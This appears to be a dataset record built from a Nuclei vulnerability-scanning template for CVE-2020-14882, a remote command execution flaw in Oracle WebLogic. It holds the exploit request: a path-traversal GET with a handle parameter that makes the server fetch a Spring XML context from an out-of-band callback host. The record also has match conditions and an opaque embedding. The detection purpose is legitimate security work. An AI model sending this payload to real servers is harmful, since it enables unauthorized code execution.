# Slot: dc9cca03bbc04f9f
## Domain
security/nuclei/critical

## Invariant
Oracle Weblogic Server - Remote Command Execution

## Context
tags: cve2020, cve, oracle, rce, weblogic, oast, kev, vkev, vuln
cwe: 
provenance: nuclei-templates/http/cves/2020/CVE-2020-14882.yaml

## Actions
- mimic:http_request method=GET paths=["{{BaseURL}}/console/images/%252e%252e%252fconsole.portal?_nfpb=true&_pageLabel=&handle=com.bea.core.repackaged.springframework.context.support.FileSystemXmlApplicationContext('http://{{interactsh-url}}')"]

## Gate
- word part=header values=['ADMINCONSOLESESSION'] cond=or
- word part=interactsh_protocol values=['http'] cond=or

## Embedding
9fD+3xvv/xnm+BXxAgYD/PIYCvwBCQHl9BT74v7SAO74BAX4/fb6Bx397wkF7gb7Cwoc/wgQE+MXEfEE+gfOGfkBFfX5AfIH+RoIB/4DCODh8AAD9gz5GysPAAQb3eYECwH/f/IE9PcYBPftAA4OBBDzBukOBgf6+/sK+h4DGhcC/Qz9BQALDhXuBPzsBvbvAhcBAe3lBST5BfAUEhj19xj9ATsL0QEMEgQA9f33AO0CGQYG+wcEEfD64gL+7vLx7BgVBQvhAfA5Df4M6O7s8fT/9xUJBMII8CAaBP4e7YIB/PT3Av/5/fkcFPHQ7/gc9vUDAuvt8hQWNQAj7xAOEdcBCBAeAQDz+wTkFOoJABb+BA30Cwr9+vH3/hr86vEV8hn8Lc7qKfH4FfXfCQAQ++0J+foRBPwW8QT53/0VBZgIFgD5/AzW1f8OB+v9ASMm3wfr9gs4BAX3+hQPB/j8B//9//QQBfb0EBEDB/7z8Q70AusF+hgNDO/sCQHxGxD7

## Metadata
- source: marked
- severity: critical
